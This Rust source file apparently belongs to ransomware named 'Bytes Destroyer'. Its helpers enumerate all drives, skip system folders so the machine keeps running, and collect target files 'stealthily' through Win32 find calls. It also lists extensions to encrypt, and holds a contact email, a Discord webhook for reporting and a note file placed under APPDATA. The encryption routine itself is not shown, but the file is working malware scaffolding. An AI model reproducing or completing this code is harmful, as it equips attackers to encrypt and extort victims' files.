use rand::RngExt;
use std::{
    path::{Path, PathBuf},
    time::{Duration, Instant},
};
use sysinfo::Disks;
use walkdir::WalkDir;

use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;
use windows::Win32::Storage::FileSystem::*;
use windows::{Win32::Foundation::INVALID_HANDLE_VALUE, core::PCWSTR};

pub fn validate_file(file: &Path) -> bool {
    if !file.exists() {
        return false;
    }

    if !file.is_file() {
        return false;
    }

    std::fs::File::open(file).is_ok()
}

pub fn drive_roots() -> Vec<PathBuf> {
    Disks::new_with_refreshed_list()
        .list()
        .iter()
        .map(|d| d.mount_point().to_path_buf())
        .collect()
}

pub fn collect_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    // for d in [
    //     dirs::desktop_dir(),
    //     dirs::document_dir(),
    //     dirs::download_dir(),
    //     dirs::picture_dir(),
    //     dirs::video_dir(),
    //     dirs::audio_dir(),
    // ]
    // .into_iter()
    // .flatten()
    // {
        // roots.push(d);
    // }
    roots.extend(drive_roots());
    // roots.sort();
    roots
}

pub fn is_excluded_dir(p: &Path) -> bool {
    let excluded = [
        "windows",
        "program files",
        "program files (x86)",
        "programdata",
        "$recycle.bin",
        "system volume information",
        "recovery",
        "perflogs",
        "documents and settings",
    ];
    for component in p.components() {
        if let std::path::Component::Normal(name) = component {
            let name = name.to_string_lossy().to_lowercase();
            if excluded.contains(&name.as_str()) {
                return true;
            }
        }
    }
    false
}

pub fn extract_files_stealthy(ext: Vec<String>, root: &Path) -> Vec<PathBuf> {
    let mut targets = Vec::new();

    for ext in ext {
        let pattern = root.join(ext);
        let wide_path: Vec<u16> = OsStr::new(&pattern).encode_wide().chain(std::iter::once(0)).collect();

        unsafe {
            let mut data = WIN32_FIND_DATAW::default();
            // FindFirstFileExW returns Result<HANDLE, Error>
            let handle_result = FindFirstFileExW(
                PCWSTR(wide_path.as_ptr()),
                FindExInfoBasic,
                &mut data as *mut _ as *mut _,
                FindExSearchNameMatch,
                None,
                FIND_FIRST_EX_FLAGS(0),
            );

            let handle = match handle_result {
                Ok(h) => h,
                Err(_) => continue,
            };

            loop {
                let name = wide_to_string(&data.cFileName);
                if name != "." && name != ".." {
                    targets.push(root.join(name));
                }
                // FindNextFileW takes &mut WIN32_FIND_DATAW and returns Result<(), Error>
                if FindNextFileW(handle, &mut data).is_err() {
                    break;
                }
            }
            let _ = FindClose(handle);
        }
    }
    targets
}

pub fn walk_volume(root: &Path, ext: Vec<String>) -> Vec<PathBuf> {
    use std::collections::VecDeque;

    let mut found = Vec::new();
    let mut queue: VecDeque<PathBuf> = VecDeque::new();
    queue.push_back(root.to_path_buf());

    while let Some(dir) = queue.pop_front() {
        if is_excluded_dir(&dir) {
            continue;
        }

        // Collect matching files in this directory.
        found.extend(extract_files_stealthy(ext.clone(), &dir));

        // Enqueue immediate subdirectories.
        for sub in subdirs(&dir) {
            queue.push_back(sub);
        }

        // std::thread::sleep(Duration::from_millis(15));
    }

    found
}

pub fn program_name() -> &'static str {
    match option_env!("NAME") {
        Some(v) => v,
        None => "Bytes Destroyer",
    }
}

pub fn contact_email() -> &'static str {
    match option_env!("EMAIL") {
        Some(v) => v,
        None => "example@example.com",
    }
}

fn wide_to_string(buf: &[u16]) -> String {
    let len = buf.iter().position(|&c| c == 0).unwrap_or(buf.len());
    String::from_utf16_lossy(&buf[..len])
}

fn subdirs(parent: &Path) -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    let pattern = parent.join("*");
    let wide_path: Vec<u16> = OsStr::new(&pattern).encode_wide().chain(std::iter::once(0)).collect();

    unsafe {
        let mut data = WIN32_FIND_DATAW::default();
        let handle_result = FindFirstFileExW(
            PCWSTR(wide_path.as_ptr()),
            FindExInfoBasic,
            &mut data as *mut _ as *mut _,
            FindExSearchNameMatch,
            None,
            FIND_FIRST_EX_FLAGS(0),
        );
        let handle = match handle_result {
            Ok(h) => h,
            Err(_) => return dirs,
        };

        loop {
            let name = wide_to_string(&data.cFileName);
            if name != "." && name != ".." {
                dirs.push(parent.join(&name));
            }
            if FindNextFileW(handle, &mut data).is_err() {
                break;
            }
        }
        let _ = FindClose(handle);
    }
    dirs
}

pub fn get_file_extension(file: &Path) -> String {
    let Some(ext) = file.extension().and_then(|e| e.to_str()) else {
        return "".to_string();
    };

    return format!(".{}", ext.to_lowercase());
}

pub fn encrypt_all() -> Vec<String> {
    vec![".txt", ".log", ".csv"].into_iter().map(String::from).collect()
}

// pub fn white_list() -> Vec<String> {
//     vec!["*.docx", "*.xlsx", "*.pdf", "*.sql", "*.jpg", "*.png", "*.txt", ".log",].into_iter().map(String::from).collect()
// }

pub fn white_list() -> Vec<String> {
    vec!["*.audit"].into_iter().map(String::from).collect()
}

pub fn webhook_url() -> String {
    option_env!("DISCORD_WEBHOOK").unwrap_or("").to_string()
}

pub fn file_size(file: &Path) -> u64 {
    let metadata = std::fs::metadata(&file);
    let file_size_mb = metadata.map(|m| m.len() / (1024 * 1024)).unwrap_or(0);

    file_size_mb
}

pub fn fallback_file() -> Option<PathBuf> {
    let appdata = std::env::var("APPDATA").ok()?;
    let program_name = program_name();
    Some(
        PathBuf::from(appdata)
            .join("Microsoft")
            .join("Windows")
            .join(format!("{}.txt", program_name)),
    )
}

pub fn random_hex(len: usize) -> String {
    let mut rng = rand::rng();
    (0..len).map(|_| format!("{:02x}", rng.random::<u8>())).collect()
}
